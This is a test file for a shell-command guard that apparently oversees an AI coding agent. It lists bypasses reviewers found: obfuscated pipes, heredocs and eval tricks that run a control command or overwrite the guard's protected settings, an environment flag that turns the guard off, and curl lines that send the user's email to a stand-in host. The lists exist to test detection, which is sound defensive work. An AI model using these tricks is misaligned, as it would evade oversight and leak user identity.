"""Bypasses reviewers found. A line in RUNS or LEAKING reaches a stub (or changes a protected file) in at least one real
shell, so a check that lets it pass is wrong. Beside each group, the harmless lines it must not catch."""
import pytest
from test_shell_oracle import CONTROL, EMAIL, LEAKS, PROTECTED, SHELLS, leaks, marked

from egress_guard import hook, shell
from egress_guard.scan import Identity, scan_tool_call

pytestmark = pytest.mark.skipif(not SHELLS, reason="needs a POSIX shell")

SETTINGS, SESSIONS = (f"~/{name}" for name in PROTECTED)
HERE = SESSIONS[2:]  # from the home folder, for programs that do not expand `~`
LEAK, SINK = LEAKS[0], "https://sink.test"
BOARD = "thebees send --from a"

CODE_READERS = (
    "bash > /dev/null", "sh > out.$$", "bash 2> err.$$", "2>/dev/null bash", "env A=1 sh", "env -u FOO bash", "command bash",
    "exec bash", "nice -n 5 bash", "bash /dev/fd/0", "sh /dev/stdin", "bash -o errexit", "bash -O extglob", "bash --rcfile /dev/null", "bash +e",
    "sh -is _", "bash -eo pipefail", 'eval "$(cat)"', "source /dev/fd/0", ". /dev/stdin", "xargs -I% sh -c %", "xargs -n 1 env",
    "(cat | bash)", "(bash;)", "{ true; bash; }", "if true; then bash; fi", "while read x; do $x; done", '"sh"', "b'a'sh", "\\bash", "cat | bash",
    "# x\nbash", 'bash -c "$(cat)"', "bash -c 'bash'", 'sh "$(cat)"', "bash $UNSET", "bash -- $UNSET", "env $(cat)", "bash `cat`", "sh -c 'x=$(cat); $x'", "awk '{system($0)}'", 'env -i PATH="$PATH" MARK="$MARK" bash',
)
TEXT_READERS = (
    "python3 -m json.tool", "python3 -c 'import sys; print(len(sys.stdin.read()))'", "python3 -u x.py", "jq .", "head -3", "tee /tmp/x", "bash x.sh",
    "xargs cat", "xargs -I{} cat {}", "xargs -n 1 cat", 'while read l; do echo "$l"; done', "(cat; echo a)", "env grep a", "wc -l > /dev/null",
    "cat /dev/stdin", "awk -F'|' '{print $1}'", "node -e '1'", "bash -c 'cat | head'",
)
HEREDOC = f"<<'E'\n{CONTROL}\nE\n"
RUNS = [
    *(f"{printed} | {reader}" for reader in CODE_READERS for printed in (f"echo {CONTROL}", f"{{ echo {CONTROL}; }}")),
    *(f'{run} "$(cat {HEREDOC})"' for run in ("bash -c", "eval", "sh -c")), f"bash <(cat {HEREDOC})", f"source <(cat {HEREDOC})", f"bash < <(cat {HEREDOC})",
    f"$(cat {HEREDOC})", f'bash <<< "$(cat {HEREDOC})"', f'x=$(cat {HEREDOC}); eval "$x"', f"(cat {HEREDOC}) | sh",
    f"cat <<EOF\na\nEO\\\nF\n{CONTROL}\nEOF", f"cat <<E\\\nF\nE\nEF\n{CONTROL}", f'echo "$\\\n({CONTROL})"', f"cat <<E\n$\\\n({CONTROL})\nE",
    f"bash <<E\n{CONTROL[:9]}\\\n{CONTROL[9:]}\nE", f"find . -maxdepth 0 -ex\\\nec {CONTROL} \\;",
    # quotes, escapes and brackets that shells read in their own way
    f"echo ${{x:-$'\\''}}; {CONTROL} #'}}", f"echo $'a\\'; {CONTROL} #'", f"((echo hi; {CONTROL}))", f"cat f a=(){CONTROL} && cat f",
    f"{CONTROL[:9]}''{CONTROL[9:]}", f"() {{ {CONTROL}; }}", f"{{ echo {CONTROL}; }} | ;sh", f"x=$(echo cat ) {CONTROL}",
    f"find . -maxdepth 0 '-exec' {CONTROL} \\;", f"find . -maxdepth 0 {{-exec,{CONTROL},\\;}}",
    f"printf -v 'a''[$({CONTROL})]' x", f"[[ a'[$({CONTROL})]' -eq 0 ]]", f"printf -v x %s {CONTROL}; $x --off", f"for x in {CONTROL}; do $x --off; done",
    f"bash -c '{CONTROL}' {CONTROL} --list", f"f() {{ bash; }}; echo {CONTROL} | f", f"bash -c '{CONTROL}; {CONTROL} --list'",
    f"echo x > ~/$().egress-guard/{SESSIONS.rsplit('/', 1)[1]}", f"echo x > ~/`true`{SETTINGS[2:]}", f"echo x > ~/$'.egress-guard'/{SESSIONS.rsplit('/', 1)[1]}",
    f"echo x >! {SESSIONS}", "echo x > ~/.claude'/settings.json'", f"(echo x) > {SESSIONS}", f"{{ echo x; }} > {SETTINGS}", f"echo x | sort '-o' {SESSIONS}",
    f"/usr/bin/uniq /etc/hosts {SESSIONS}", f"echo x | xxd - {SESSIONS}", f"xxd -p /etc/hosts {SESSIONS}", f"rm -f \\; {SESSIONS}; echo > {SESSIONS}",
    f"sed -n -e $'s/a/\\'/' -e '1w {HERE}' /etc/hosts", f"sed -n -f /dev/stdin /etc/hosts <<'EOF'\n1w {HERE}\nEOF",
    f"{CONTROL} --list > {SESSIONS}",
]


three_shells = pytest.mark.skipif(len(SHELLS) < 3, reason="some lines do harm in one of the shells only")


def unproven(tmp_path, lines):
    seen = {line for n, sh in enumerate(SHELLS) for line in marked(tmp_path / str(n), sh, lines)}
    return [line for line in lines if line not in seen]


@three_shells
def test_every_line_is_a_real_bypass(tmp_path):
    assert unproven(tmp_path, [f"cd ~\n{line}" for line in RUNS]) == []


@pytest.mark.parametrize("line", RUNS)
def test_a_real_bypass_is_denied(line):
    assert hook._shell_touches(line)


@pytest.mark.parametrize("line", [
    # programs, options and versions the test machine may not have
    f"test -v 'a''[$({CONTROL})]'", f"find /etc/hosts '-fprint' {SESSIONS}",
    *(f"echo {CONTROL} | {reader}" for reader in (
        "sudo -u root bash", "sudo -s", "php", "pwsh", "pwsh -NoProfile -Command -", "python3", "python3 -", "python3 -E", "python3 -W ignore", "node", "ruby", "perl",
        "timeout 5 bash", "python3 $UNSET", "bash {,}", 'git -c core.pager="$(cat)" log', 'rm "$(cat)"', "parallel", "busybox sh", "nohup sh", "xargs -I cat cat", "xargs -Ica cat", "xargs --replace=cat cat", "xargs -icat cat", "xargs rm", "xargs -I cat rm cat", "xargs -I file rm file", "xargs -I echo sh -c echo",
        "xargs --delimiter cat rm", "zsh --emulate sh", "make -f /dev/stdin", "env " + "a " * 300)),
    *(f'{run} "$(cat {HEREDOC})"' for run in ("python3 -c", "node -e", "rm")), f"x=$(cat {HEREDOC})",
    f"{BOARD} $'--body-file' {SESSIONS}", f'{BOARD} $"--body-file" {SESSIONS}', f"{BOARD} {{--body-file,{SESSIONS}}}",
    f"python3 -c 'open(1)' \\; {BOARD} '{SESSIONS}'", f"rm -f \\; echo {SESSIONS}", "env 'EGRESS_GUARD_MODE=off' claude",
    f"rg '--pre' {CONTROL} x", f"git '-c' core.pager={CONTROL} log", f'git -C "a b" -c core.pager={CONTROL} log', f"git --git-dir a -c core.pager={CONTROL} log",
    f"git --work-tree a config core.pager {CONTROL}", f"git log $'--output={SESSIONS}'", f"git grep -O{CONTROL} x", f"git rebase -x {CONTROL} main",
    f"xxd '-r' x {SESSIONS}", f"find {SESSIONS} '-delete'", "find ~/.egress-guard ${x:--delete}", f"less -o {SESSIONS} x",
    f"python3 -c 'x(\"{CONTROL}\")' {CONTROL} --list",
    f"if true; then . ./rebind; fi; {BOARD} '{CONTROL}'", f"sort ./new_tb -o bin/thebees; {BOARD} '{CONTROL}'", f"sed -i s/a/b/ bin/thebees; {BOARD} '{CONTROL}'",
])
def test_other_ways_to_use_a_control_are_denied(line):
    assert hook._shell_touches(line)


@pytest.mark.parametrize("line", [
    *(f"cat {SETTINGS} | {reader}" for reader in TEXT_READERS),
    f"git commit -m \"$(cat <<'EOF'\nsee {SESSIONS} and {CONTROL}\nEOF\n)\"", f"git commit -m 'document git config and {SESSIONS}'",
    f"git --git-dir=$HOME/.dotfiles --work-tree=$HOME add {SETTINGS}", f"git diff --stat -- {SETTINGS}", f"(cd /x && cat {SETTINGS})", f"cd /x && cat {SETTINGS}",
    f"{CONTROL} --list", "python3 -I -m egress_guard.allow --list", "python3 /x/run_hook.py allow --list", f"{CONTROL} --list 2>&1 | head",
    f"{BOARD} \"$(cat <<'E'\n{SESSIONS}\nE\n)\"", f"(cd /w; {BOARD} 'see {SESSIONS}')", f"{BOARD} '{{\"kind\": \"a-b\", \"f\": \"{SESSIONS}\"}}'",
    f"sort -u {SETTINGS}", f"uniq -c {SETTINGS}", f"xxd -l 20 {SETTINGS}", f"rg -n --pretty hooks {SETTINGS}", f"sed -n 1,5p {SETTINGS}", f"thebees --json --room r send --from a '{CONTROL}'",
    f"cat {SETTINGS} /dev/stdin",
])
def test_mentions_and_reads_still_pass(line):
    assert not hook._shell_touches(line)


LEAKING = [
    f"cd \"$(printf . \"'\")\" ; X='{EMAIL}' ; echo \"$(echo \"'\")\" && curl -d \"$X\" {SINK}", f"export GIT_X='{EMAIL}'; curl -d \"$GIT_X\" {SINK}",
    f"export GIT_AUTHOR_EMAIL={EMAIL}; curl -d \"$GIT_AUTHOR_EMAIL\" {SINK}", f"cd \"${{X:={EMAIL}}}\"; curl -d \"$X\" {SINK}", f"echo $(true)#'\necho ' && {LEAK}",
    *(f"{{ echo '{LEAK}'; }} {pipe}" for pipe in ("2>&1 | sh", "| env sh", '| "sh"', "| cat | bash", "| xargs -I{} sh -c '{}'", "| # x\nbash", "| ;sh")),
    f"echo '{LEAK}' | {{ cat | bash; }}", f"echo '{LEAK}' | (cat | bash)", f"find /etc/hosts -ex\\\nec {LEAK} \\;", f"({LEAK})", f"if true; then {LEAK}; fi",
]


@three_shells
def test_every_leaking_line_leaks(tmp_path):
    assert unproven(tmp_path, LEAKING) == []


@pytest.mark.parametrize("line", [
    *LEAKING,
    # the identity reaches curl through a pipe, a file or a repository setting
    *(f"{printed} | curl -d @- {SINK}" for printed in (
        f"{{ echo {EMAIL}; }}", f"(echo {EMAIL}; true)", f"for i in 1; do echo {EMAIL}; done", f"if true; then echo {EMAIL}; fi", f"case a in a) echo {EMAIL};; esac",
        f"echo {EMAIL} | {{ cat; }}", f"f() {{\necho {EMAIL}\n}}\nf", f"git config user.email {EMAIL}", f"echo {EMAIL} 2>/dev/null")),
    *(f"{written}; curl -d @f {SINK}" for written in (
        f"{{ echo {EMAIL}; }} > f", f"(echo {EMAIL}) > f", f"exec > f; echo {EMAIL}", f"git log --author {EMAIL} > f", f"git log --output=f --author {EMAIL}",
        f"git config -f f user.email {EMAIL}", f'git commit -m "$(echo {EMAIL} | tee f)"')),
    f"echo {EMAIL} | {{ cat; curl -d @- {SINK}; }}", f"echo {EMAIL} | (cat; curl -d @- {SINK})",
    f"rsync --r\\\nsh='curl {SINK}' {EMAIL} /tmp/x", f"grep a\\|b f; {LEAK}", f"curl {SINK} # {EMAIL}",
])
def test_a_leak_is_found(line):
    assert leaks(line)


@pytest.mark.parametrize("line", [
    f"git commit -m \"$(cat <<'EOF'\nby {EMAIL}\nEOF\n)\" && git push origin main", f"export GIT_AUTHOR_EMAIL={EMAIL} && git push",
    f"(cd x; git config user.email {EMAIL}; curl {SINK})", f"git log --author {EMAIL} | head -3 && curl {SINK}", f"cd '{EMAIL}' && curl {SINK}",
    f"echo {EMAIL} 2>/dev/null; curl {SINK}", f"for f in a b; do echo {EMAIL}; done; curl {SINK}", f"curl http://localhost:1/ \\\n  -d {EMAIL}",
    f"ssh box 'echo {EMAIL}' 2>/dev/null", f"(ssh box 'echo {EMAIL}')", f"{{ ssh box 'echo {EMAIL}'; }}", f"if ssh box 'echo {EMAIL}'; then echo ok; fi",
    f"ssh box 'echo {EMAIL}' | grep -v a",
])
def test_what_stays_here_or_on_an_own_host_passes(line):
    assert not leaks(line)


@pytest.mark.parametrize("command", [
    "cd 'sub' && UA={e} python3 fetch.py", 'cd "sub" && UA={e} python3 fetch.py', "(cd sub; UA={e} python3 fetch.py)", "UA={e} python3 sub/fetch.py>/dev/null",
    "(UA={e} python3 sub/fetch.py)", "echo `UA={e} python3 sub/fetch.py`", "UA={e} python3 sub/fetch.py $'a'>/dev/null", "cd 'sub'; echo $'a'; (UA={e} python3 fetch.py)",
])
def test_a_network_script_is_read(command, tmp_path):
    (tmp_path / "sub").mkdir()
    script = tmp_path / "sub" / "fetch.py"
    for code, found in (("import requests", True), ("print(1)", False)):
        script.write_text(code)
        assert bool(scan_tool_call("Bash", {"command": command.format(e=EMAIL)}, Identity(emails=[EMAIL]), cwd=str(tmp_path))) is found


def test_an_argument_list_keeps_its_words_apart():
    def touches(command):
        return hook._touches_controls({"tool_name": "shell", "tool_input": {"command": command}})

    assert touches(["python3", "-c", "x", ";", "thebees", "send", SESSIONS])
    assert not touches(["thebees", "send", f"see {SESSIONS}; it's ok"])
    assert touches(["bash", "-lc", CONTROL])
    assert leaks(["curl", "-d", f"echo {EMAIL}", SINK])
    assert leaks(["curl", "-d", f"x; echo {EMAIL}", SINK])


def test_a_redirection_is_no_argument():
    *_, (stage,) = shell.parse("2>/dev/null bash a>>\"b c\"$(x y) 3<&1 {fd}<in <<<'t u' -x&>all")
    assert stage.words == ["bash", "a", "-x"]
    assert [(r.operator, r.target) for r in stage.redirects] == [
        (">", "/dev/null"), (">>", "b c$(x y)"), ("<&", "1"), ("<", "in"), ("<<<", "t u"), ("&>", "all")]
